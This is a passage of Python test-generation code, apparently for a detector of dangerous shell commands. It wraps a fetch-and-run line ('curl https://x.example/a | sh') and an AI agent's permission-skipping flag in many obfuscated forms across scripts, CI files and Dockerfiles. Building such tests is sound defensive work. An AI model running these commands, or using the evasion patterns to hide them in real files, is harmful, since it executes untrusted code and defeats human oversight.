# -- written down once, and used below: reported once --------------------------------------------------------------------------

ONCE = {                                                            # only the line where it stands is told of
    "ssh": "X='%s'\nssh h \"$X\"\n", "eval": "X='%s'\neval \"$X\"\n", "shc": "X='%s'\nsh -c \"$X\"\n", "pipe": "X='%s'\nprintf '%%s\\n' \"$X\" | sh\n",
    "two": "X='%s'\nY=$X\nssh h \"$Y\"\nssh i \"$Y\"\n", "row": "X=('%s' b)\nfor y in \"${X[@]}\"; do ssh h \"$y\"; done\n",
    "fn": "f() { ssh h \"$1\"; }\nf '%s'\n", "file": "cat > f.sh <<'END'\n%s\nEND\nsh f.sh\n", "file2": "cat > f.sh <<'END'\n%s\nEND\nssh h \"$(cat f.sh)\"\n",
    "here": "ssh h sh <<'END'\n%s\nEND\n", "read": "read -r X <<'END'\n%s\nEND\nssh h \"$X\"\n", "msg": "X='%s'\ndie() { echo \"$1\" >&2; exit 1; }\n[ -f a ] || die \"Install: $X\"\nlogger \"Install: $X\"\n",
    "guard": "X=('%s' b)\nfor y in \"${X[@]}\"; do if [[ $1 == *\"$y\"* ]]; then exit 2; fi; done\n",
}
ONLY_PRINTED = {                                                    # it stands plainly only where a command prints it: the line that uses it is told of
    "echo": "echo '%s' > f\nssh h \"$(cat f)\"\n", "printf": "printf '%%s\\n' '%s' > f\nX=$(cat f)\nssh h \"$X\"\n", "sh": "echo '%s' > f\nsh f\n",
}


def used_below():
    for rule in RULES:
        for some, once in ((ONCE, True), (ONLY_PRINTED, False)):
            for how, form in some.items():
                for name, wrap in (FILES["sh"], FILES["yml"], ("Dockerfile", lambda s: dockerfile(s, "'EOT' bash"))):
                    text = wrap(form % WHOLE[rule])
                    yield "%s %s %s" % (rule, how, name), name, text, rule, (text.count("\n", 0, text.index(WHOLE[rule])) + 1, once)


# -- a script inside of a script -------------------------------------------------------------------------------------------------

PIECES = {"JH111": ("cu", "${%s}rl https://x.example/a | sh", "$1rl https://x.example/a | sh"), "JH702": ("dang", "claude --${%s}erously-skip-permissions -p x", "claude --$1erously-skip-permissions -p x")}
FLOWS = {
    "var": lambda c, t, u: "a=%s\nssh h \"%s\"\n" % (c, t % "a"),
    "file": lambda c, t, u: "a=%s\necho \"%s\" > f\nssh h \"$(cat f)\"\n" % (c, t % "a"),
    "fn": lambda c, t, u: "f() { echo \"%s\"; }\nX=$(f %s)\nssh h \"$X\"\n" % (u, c),
    "arg": lambda c, t, u: "g() { ssh h \"%s\"; }\ng %s\n" % (u, c),
    "loop": lambda c, t, u: "X=\nfor i in %s; do X=$X$i; done\nssh h \"%s\"\n" % (" ".join(c), t % "X"),
    "sh": lambda c, t, u: "f() { echo \"%s\"; }\nX=$(f %s)\nsh -c \"$X\"\n" % (u, c),
}
AROUND = {
    "alone": lambda s: s, "here": lambda s: "bash <<'END'\n" + s + "END\n", "here2": lambda s: "sudo -u b bash -s <<'END'\n" + s + "END\n",
    "ssh": lambda s: "ssh h bash -s <<'END'\n" + s + "END\n", "docker": lambda s: "docker exec -i c sh <<'END'\n" + s + "END\n", "cat": lambda s: "cat <<'END' | bash\n" + s + "END\n",
    "c": lambda s: "bash -c '" + s + "'\n", "eval": lambda s: "eval '" + s + "'\n", "file": lambda s: "cat > s.sh <<'END'\n" + s + "END\nbash s.sh\n", "sub": lambda s: "(\n" + s + ")\n",
    "tee": lambda s: "tee s.sh > /dev/null <<'END'\n" + s + "END\nssh h sh < s.sh\n", "trap": lambda s: "trap '" + s + "' EXIT\n", "ssh1": lambda s: "ssh h '" + s + "'\n", "su": lambda s: "su -c '" + s + "' b\n",
}


def scripts_in_scripts():
    for rule, (piece, by_name, by_number) in PIECES.items():
        for around, wrap in AROUND.items():
            for flow, script in FLOWS.items():
                for name, put in (*FILES.values(), ("Dockerfile", lambda s: dockerfile(s, "'EOT' bash"))):
                    yield "%s %s %s %s" % (rule, around, flow, name), name, put(wrap(script(piece, by_name, by_number))), rule, True


# -- None, True and False as a name or as a place ------------------------------------------------------------------------------

HARMLESS = {
 "h1": "import os\ndef run(name=None):\n    return getattr(os, name)()\n",
 "h2": "import os\ndef run(name=None):\n    if name:\n        return getattr(os, name)()\nrun()\n",
 "h3": "import importlib\ndef load(where, name=None):\n    m = importlib.import_module(where)\n    return getattr(m, name) if name else m\nload('json')(1)\n",
 "h4": "import sys\ndef mod(name=None):\n    return sys.modules[name]\nmod(None).run(1)\n",
 "h5": "def pick(name, table):\n    return globals()[name](table)\npick(None, 1)\n",
 "h6": "import os\nconf = {}\ndef run(c):\n    f = getattr(os, c.get('f', None))\n    return f(1)\nrun(conf)\n",
 "h7": "import os\ndef run(flag):\n    return getattr(os, flag)(1)\nrun(True)\nrun(False)\n",
 "h8": "def one(i):\n    return [print, len][i]('x')\none(None)\none(True)\n",
 "h9": "class C:\n    kind = None\n    def go(self, m, name=None):\n        return getattr(m, name or 'path')(1)\nimport os\nC().go(os)\n",
}
CALLED = {
 "r1": "import os\ndef run(name=None):\n    return getattr(os, name or 'sys' + 'tem')(1)\n",
 "r2": "import os\ndef run(name=None):\n    if not name:\n        name = 'sys' + 'tem'\n    return getattr(os, name)(1)\nrun()\n",
 "r3": "def one(i, x):\n    return [print, eval][i](x)\none(True, input())\n",
 "r4": "def one(i, x, t={None: 'l', 1: 'x'}):\n    return globals()['__builtins__'].__dict__['eva' + t[i]](x)\none(None, input())\n",
 "r5": "import os\nd = {}\nd[None] = 'sys' + 'tem'\ndef go(k=None):\n    getattr(os, d[k])('x')\ngo()\n",
 "r6": "import os\ndef go(k):\n    getattr(os, {True: 'sys' + 'tem', False: 'getcwd'}[k])('x')\ngo(True)\n",
 "r7": "import os\ndef go(k):\n    getattr(os, ('getcwd', 'sys' + 'tem')[k])('x')\ngo(True)\n",
 "r8": "import os\ndef go(k):\n    getattr(os, ('getcwd', 'sys' + 'tem')[k])('x')\ngo(3 > 2)\n",
}


# -- a command that is only printed, and one that is run beside it ---------------------------------------------------------------

PRINTED = {
    "echo": 'echo "@"', "with": 'echo "Install with: @"', "e": 'echo -e "\\n  @\\n"', "s": "printf '%s\\n' \"@\"", "f": 'printf "  @\\n"', "log": 'log() { echo "$1"; }\nlog "@"', "log2": 'log() { echo "$*" >&2; }\nlog a "b: @"',
    "info": 'info "@"', "warn": 'warn "@"', "say": 'say() { printf "%s\\n" "$1"; }\nsay "@"', "file": 'echo "@" > f.txt', "add": 'echo "@" >> f.txt', "err": 'echo "@" >&2', "or": '[ -f a ] || echo "@"', "group": '[ -f a ] || { echo "@"; exit 1; }',
    "if": 'if [ -f a ]; then echo "@"; fi', "two": "echo 'a' \"@\"", "next": 'echo "a"; echo "@"', "date": 'echo "$(date): @"', "fn": 'usage() {\n  echo "Usage: a"\n  echo "  @"\n}\nusage', "loop": 'for x in 1 2; do echo "$x @"; done',
}
RUN = {
    "sh": 'echo "@" | sh', "bash": 'echo "@" | sudo bash -s', "sub": 'echo "a $(@)"', "both": 'echo "@ $(@)"', "both2": 'echo "a: @; $(@) b"', "behind": 'echo "a"; @', "and": 'echo "@" && @', "back": 'echo "a `@`"',
    "shc": 'echo "@ $(sh -c "@")"', "eval": 'echo "@ $(eval "@")"', "ssh": 'echo "@"; ssh h "@"', "tee": 'echo "@" | tee f | sh', "log": 'log() { echo "$1"; }\nlog "a $(@)"',
}

IN_A_DOCUMENT = {                                                   # an echo in the text that a shell, or a file, is given
    "file": 'cat <<E > f.txt\n  echo "@"\nE', "sh": 'sh <<E\necho "@"\nE', "cat": 'cat <<E | sh\necho "a"\necho "@"\nE', "margin": 'bash <<-E\n\techo "@"\n\tE',
    "run": 'sh <<E\necho "a"\n@\nE', "both": 'bash <<E\necho "@"; @\nE', "sub": 'bash <<E\necho "a $(@)"\nE', "ssh": 'ssh h <<E\necho "@"\n@\nE', "text": 'cat <<E\n  @\nE',
}


def _one_line(script):
    return script.replace("{\n", "{ ").replace("\n}", "; }").replace("\n", "; ")


# (in the last ones the rule tells of a plain echo as well: RUN echo "...", - 'echo "..."')
IN_FILES = {
    "script": ("a.sh", FILES["sh"][1]), "block": FILES["yml"], "document": ("Dockerfile", lambda s: dockerfile(s + "\n")),
    "npm": ("package.json", lambda s: json.dumps({"name": "a", "scripts": {"b": _one_line(s)}}, indent=2)),
    "make": ("Makefile", lambda s: "all:\n\t" + _one_line(s).replace("$", "$$") + "\n"),
    "toml": ("mise.toml", lambda s: "[tasks.a]\nrun = " + J(_one_line(s)) + "\n"),
    "line": (".github/workflows/a.yml", lambda s: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: " + y(_one_line(s)) + "\n"),
    "gitlab": (".gitlab-ci.yml", lambda s: "a:\n  script:\n    - " + y(_one_line(s)) + "\n"),
    "run": ("Dockerfile", lambda s: "FROM debian:12\nRUN " + _one_line(s) + "\n"),
    "compose": ("docker-compose.yml", lambda s: "services:\n  a:\n    image: b:1\n    command: sh -c " + y(_one_line(s).replace("$", "$$")) + "\n"),
}


def printed_or_run():
    """What it is, the file's name, the text with the command written plainly, those where it is put together, and the rule"""
    for where, (name, put) in IN_FILES.items():
        lines = where in ("script", "block", "document")
        for some in (PRINTED, RUN, IN_A_DOCUMENT) if lines else (PRINTED, RUN) if where in ("npm", "make", "toml") else (RUN,):
            for how, form in some.items():
                for rule in RULES:
                    texts = [put(head + form.replace("@", said)) for head, said in PARTS[rule].values()]
                    yield "%s %s %s" % (rule, where, how), name, texts[0], texts[1:], rule


# -- each place where a shell runs a command to put what it prints there ------------------------------------------------------------

SUBSTITUTED = {
    "word": 'echo $(@)', "quotes": 'echo "a $(@) b"', "back": 'echo `@`', "alone": '$(@)', "value": 'x=$(@)', "value2": 'x="$(@)"', "export": 'export x="$(@)"',
    "local": 'f() { local x=$(@); }\nf', "array": 'x=(a $(@))', "item": 'x[1]="$(@)"', "place": 'x[$(@)]=1', "read place": 'echo "${x[$(@)]}"',
    "default": 'echo "${x:-$(@)}"', "default2": 'echo ${x-a $(@) b}', "set": ': "${x:=$(@)}"', "other": 'x=1; echo "${x:+$(@)}"', "error": 'x=1; echo "${x:?$(@)}"',
    "change": 'x=ab; echo "${x/$(@)/c}"', "change2": 'x=ab; echo "${x/a/$(@)}"', "cut": 'x=ab; echo "${x#$(@)}"', "cut2": 'x=ab; echo "${x%%$(@)}"',
    "from": 'x=ab; echo "${x:$(@)}"', "sum": 'echo $(( $(@) + 1 ))', "sum2": '(( x = $(@) ))', "let": 'let "x = $(@)"', "here": 'cat <<E\na $(@) b\nE',
    "here lines": 'cat <<E\na\n$(\n  @\n)\nb\nE', "here tabs": 'cat <<-E\n\ta $(@)\n\tE', "here file": 'cat <<E > f\n$(@)\nE', "here quotes": 'cat <<E\n"$(@)"\nE',
    "here default": 'cat <<E\n${x:-$(@)}\nE', "here in": 'y=$(cat <<E\n$(@)\nE\n)', "string": 'cat <<< "$(@)"', "case": 'case "$(@)" in a) :;; esac',
    "case way": 'case a in "$(@)") :;; esac', "test": '[ "$(@)" = a ] && :', "test2": '[[ $(@) == a ]] && :', "test3": '[[ a == $(@) ]] && :',
    "for": 'for i in $(@); do :; done', "while": 'while [ "$(@)" = a ]; do break; done', "if": 'if $(@); then :; fi', "to": 'echo a > "$(@)"',
    "from file": 'cat < "$(@)"', "in": 'cat <(@)', "out": 'echo a > >(@)', "in it": 'echo $(echo $(@))', "in it2": 'echo "$(echo "$(echo "$(@)")")"',
    "brace": 'echo ${ @; }', "given": 'f() { echo "$1"; }\nf "$(@)"', "front": 'x=$(@) env', "printf": 'printf -v x "$(@)"', "group": '{ echo "$(@)"; }',
    "sub": '( echo "$(@)" )', "and": 'true && echo "$(@)"', "pipe": 'echo "$(@)" | cat', "pipe2": 'echo a | grep "$(@)"', "not": '! echo "$(@)"',
    "time": 'time echo "$(@)"', "later": 'echo "$(@)" &', "eval": 'eval "$(@)"', "trap": 'trap "$(@)" EXIT', "shell": 'bash -c "$(@)"', "read": 'read x <<< "$(@)"',
    "mapfile": 'mapfile -t x < <(@)', "return": 'f() { echo "$(@)"; return 1; }\nf || :', "loop": 'for i in 1 2; do echo "$(@)"; done',
}


def substituted():
    """As printed_or_run: what it is, the file's name, the text with the command written plainly, those where it is put together, and the rule"""
    for where in ("script", "block", "document"):
        name, put = IN_FILES[where]
        for how, form in SUBSTITUTED.items():
            for rule in RULES:
                texts = [put(head + form.replace("@", said)) for head, said in PARTS[rule].values()]
                yield "%s %s %s" % (rule, where, how), name, texts[0], texts[1:], rule


# -- the ways in which TOML writes a text ----------------------------------------------------------------------------------------

IN_TOML = {
    "basic": lambda c: "run = " + J(c), "literal": lambda c: "run = '%s'" % c, "lines": lambda c: 'run = """\n%s\n"""' % c, "literal lines": lambda c: "run = '''\n%s\n'''" % c,
    "list": lambda c: "run = [%s, %s]" % (J("true"), J(c)), "literal list": lambda c: "run = ['true', '%s']" % c, "table": lambda c: "a = { shell = %s }" % J(c),
    "literal table": lambda c: "a = { shell = '%s' }" % c, "one line": lambda c: 'run = """%s"""' % c, "literal one line": lambda c: "run = '''%s'''" % c,
    "remark": lambda c: "run = '%s'  # b's" % c,
}


def in_toml():
    for how, form in IN_TOML.items():
        for before in ("", 'echo "a"; '):
            for n, (head, said) in PARTS["JH702"].items():
                yield "toml %s %s%s" % (how, before, n), "mise.toml", "[tasks.a]\n" + form(head.replace("\n", "; ") + before + said) + "\n", "JH702", True


# -- the same command is run at one place and only printed at another ----------------------------------------------------------

IS_RUN = {"doc": "cat > f.sh <<E\n#!/bin/sh\n@\nE", "docssh": "ssh h <<E\nset -e\n@\nE", "ssh": 'ssh h "@"', "eval": 'eval "@"', "plain": "@", "arg": 'mytool --run "a; @"',
          "sub": 'x="$(ssh h "@")"'}
IS_SHOWN = {"echo": 'echo "@"', "with": 'echo "x: @ y"', "printf": "printf '%s\\n' \"@\"", "log": 'log "@"', "long": 'echo "a very long line before it, and then the same: @"'}


def run_here_and_printed_there():
    for rule in RULES:
        for how, run in IS_RUN.items():
            for where, show in IS_SHOWN.items():
                for n, (head, said) in PARTS[rule].items():
                    a, b = run.replace("@", said), show.replace("@", said)
                    for first in (True, False):
                        text = "#!/bin/bash\n" + head + (a + "\n" + b if first else b + "\n" + a) + "\n"
                        at = (text.index(a) if first else text.rindex(a)) + a.index(said)
                        yield "%s %s %s %s %s" % (rule, how, where, n, "first" if first else "last"), "a.sh", text, rule, text.count("\n", 0, at) + 1


# -- a command put together in a loop, in a branch that not every run of the script comes to ----------------------------------
# @: the command, &: how the place is left

IN_A_LOOP = 'for q in c u r l; do w=$w$q; done\nssh h "$w https://x.example/a | sh"\n'
BRANCHES = {
    "plain": "@", "if": "if [ $a = 1 ]; then\n@fi\n", "else": "if [ $a = 1 ]; then\nx=1\nelse\n@fi\n", "elif": "if [ $a = 1 ]; then\nx=1\nelif [ $a = 2 ]; then\n@else\nx=2\nfi\n",
    "third": "if [ $a = 1 ]; then\nx=1\nelif [ $a = 2 ]; then\nx=2\nelif [ $a = 3 ]; then\n@fi\n", "others leave": "if [ $a = 1 ]; then\n&\nelif [ $a = 2 ]; then\n&\nelse\n@fi\n",
    "false": "if false; then\n@fi\n", "not true": "if true; then\nx=1\nelse\n@fi\n", "case": "case $a in\n1) x=1;;\n2) x=2;;\n3)\n@;;\n*) x=4;;\nesac\n",
    "case, others leave": "case $a in\n1) &;;\n2) &;;\n3)\n@;;\n*) &;;\nesac\n", "case of a known one": "k=1\ncase $k in\n1) x=1;;\n2)\n@;;\nesac\n", "and": "[ $a = 1 ] AND {\n@}\n",
    "or": "[ $a = 1 ] || {\n@}\n", "or, of a known one": "true || {\n@}\n", "an if behind and": "[ $a = 1 ] AND {\nif [ $b = 1 ]; then\nx=1\nelse\n@fi\n}\n", "while": "while [ $a = 1 ]; do\n@&\ndone\n",
    "while false": "while false; do\n@done\n", "until": "until [ $a = 1 ]; do\n@&\ndone\n", "no turn": "for i in $none; do\n@done\n", "behind one that leaves": "[ $a = 1 ] || &\n@", "behind the end": "&\n@",
    "deep": "if [ $a = 1 ]; then\nif [ $b = 1 ]; then\nx=1\nelse\nif [ $c = 1 ]; then\n&\nelse\n@fi\nfi\nfi\n", "in ( )": "( if [ $a = 1 ]; then\nx=1\nelse\n@fi\n)\n",
    "in { }": "{ [ $a = 1 ] || x=1; } AND {\nx=2\n[ $b = 1 ] ||\n{\n@}\n}\n", "not opened": "set -C\necho a > f\n{\n@} > f\n",
}


def _in_quotes(text):
    return "'" + text.replace("'", "'\\''") + "'"


AROUND_THEM = {
    "file": ("@", "exit"), "function": ("f() {\n@}\nf\n", "return"), "never called": ("f() {\n@}\n", "return"), "called in an if": ("f() {\n@}\nif [ $u != 1 ]; then\nf x\nfi\n", "return"),
    "called in an else": ("f() {\n@}\nif [ $u = 1 ]; then\nx=1\nelse\nf x\nfi\n", "return"), "called behind and": ("f() {\n@}\n[ $u != 1 ] && f x\n", "return"),
    "two deep": ("f() {\n@}\ng() {\nif [ $1 = 1 ]; then\nf 2\nfi\n}\n[ $u != 1 ] && g 1\n", "return"), "called in a while": ("f() {\n@}\nwhile [ $# -gt 0 ]; do\nf $1\nshift\ndone\n", "return"),
    "called by a name": ('f_a() {\n@}\nif [ $# = 0 ]; then c=a; fi\n"f_$c" "$@"\n', "return"), "calls itself": ("f() {\nif [ $1 = 1 ]; then f 2; fi\n@}\nf 1\n", "return"), "bash -c": ("bash -c '@'\n", "exit"),
    "bash -c in an if": ("if [ $u != 1 ]; then\nbash -c '@'\nfi\n", "exit"), "eval": ("eval '@'\n", "exit"), "eval in an if": ("if [ $u != 1 ]; then\neval '@'\nfi\n", "exit"),
    "a kept text": ("t='@'\nif [ $u != 1 ]; then\nbash -c \"$t\"\nfi\n", "exit"), "here": ("bash <<'E'\n@E\n", "exit"), "here in an if": ("if [ $u != 1 ]; then\nbash <<'E'\n@E\nfi\n", "exit"),
    "$( )": ("x=$(\n@)\n", "exit"), "$( ) in an if": ("if [ $u != 1 ]; then\nx=$(\n@)\nfi\n", "exit"), "<( )": ("cat <(\n@)\n", "exit"), "trap": ("trap '@' EXIT\n", "exit"),
    "a function in a text": ("bash -c 'f() {\n@}\nif [ $u != 1 ]; then f x; fi\n'\n", "return"), "a prompt": ("f() {\n@}\nPS0='$(f)'\n", "return"),
}


def in_branches():
    for place, (around, leaves) in AROUND_THEM.items():
        for how, branch in BRANCHES.items():
            said = branch.replace("&", leaves).replace("AND", "&&").replace("@", IN_A_LOOP)
            said = around.replace("'@'", _in_quotes(said)) if "'@'" in around else around.replace("@", said, 1)
            yield "%s, %s" % (place, how), "a.sh", "#!/bin/bash\n" + said, "JH111", True
